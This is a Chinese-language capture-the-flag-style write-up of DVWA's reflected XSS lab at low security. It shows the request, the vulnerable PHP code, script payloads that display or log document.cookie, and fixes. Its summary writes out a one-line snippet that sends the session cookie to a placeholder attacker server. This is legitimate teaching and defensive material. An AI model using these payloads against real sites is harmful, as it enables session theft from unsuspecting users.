# DVWA XSS反射型 low

# 环境
http://127.0.0.1/dvwa/vulnerabilities/xss_r/
Security Level: low（小皮面板部署）

# 请求

GET 提交，payload 拼在 name 参数里：

```http
GET /dvwa/vulnerabilities/xss_r/?name=%3Cscript%3Ealert(document.cookie)%3C%2Fscript%3E HTTP/1.1
Host: 127.0.0.1
Cookie: PHPSESSID=xxx; security=low
```

后端源码（Low）：

```php
<?php
// Is there any input?
if( array_key_exists( "name", $_GET ) && $_GET[ 'name' ] != NULL ) {
    echo "<pre>Hello " . $_GET[ 'name' ] . "</pre>";
}
?>
```

输入被**原样拼接**进响应的 HTML 里，没有任何转义和过滤——用户输入直接成了页面的一部分。

# Payload
```
<script>alert("这是弹窗")</script>           #页面把输入原样拼进 HTML，脚本被执行弹出弹窗，证明 XSS 存在
<script>alert(document.cookie)</script>     #从弹窗里获取cookie → 弹出 security=low; PHPSESSID=...，当前会话凭据直接可见
<script>console.log(document.cookie)</script>      #可以在控制台打印更隐蔽 → 页面照常显示 Hello，F12 控制台才有输出
```

# 关键响应
```text
页面回显：Hello <script>alert("这是弹窗")</script>
实际效果：浏览器把 <script> 当标签解析执行 → 弹出"这是弹窗"

alert(document.cookie) → 弹窗显示 security=low; PHPSESSID=xxxx
console.log(...)       → 页面无异常（仍显示 Hello），控制台才有输出
```

# 总结

- 反射型 XSS 的本质：**用户输入被原样拼接进响应 HTML**，浏览器把恶意代码当页面自己的脚本执行。payload 在 URL 里，只在点击该链接的那次请求生效——**非持久**，需要诱骗受害者点击构造好的链接。
- 验证套路：先 `alert()` 证明脚本可执行 → 再 `alert(document.cookie)` 证明能拿到敏感信息（会话 cookie）→ 最后 `console.log` 说明输出方式可以很隐蔽。
- 危害不止弹窗：cookie 拿到后可冒充受害者登录（DVWA 的 PHPSESSID 没设 HttpOnly，`document.cookie` 能直接读）；进一步可写 `new Image().src='//攻击者服务器/?c='+document.cookie` 把 cookie 外传、伪造登录框钓鱼、注入键盘记录脚本等。
- 本关零防护：无转义、无过滤、cookie 无 HttpOnly，三者叠加才让"弹 cookie"这么顺利。

# 修复建议

1. **输出编码（根本修复）**：输出到 HTML 前用 `htmlspecialchars($name, ENT_QUOTES, 'UTF-8')` 把 `< > " '` 转成 HTML 实体，脚本代码变成纯文本显示。
2. **HttpOnly**：给 PHPSESSID 等会话 Cookie 加 `HttpOnly` 属性，`document.cookie` 读不到，即使有 XSS 也偷不走会话。
3. **CSP（Content-Security-Policy）**：响应头限制脚本来源（如 `script-src 'self'`），内联 `<script>` 不再执行，纵深防御。
4. **输入校验**：name 等字段白名单过滤（只允许字母数字），拒绝尖括号等特殊字符。
5. **使用模板引擎的自动转义**：Twig / Vue / React 等默认对插值转义，避免手写 echo 拼接。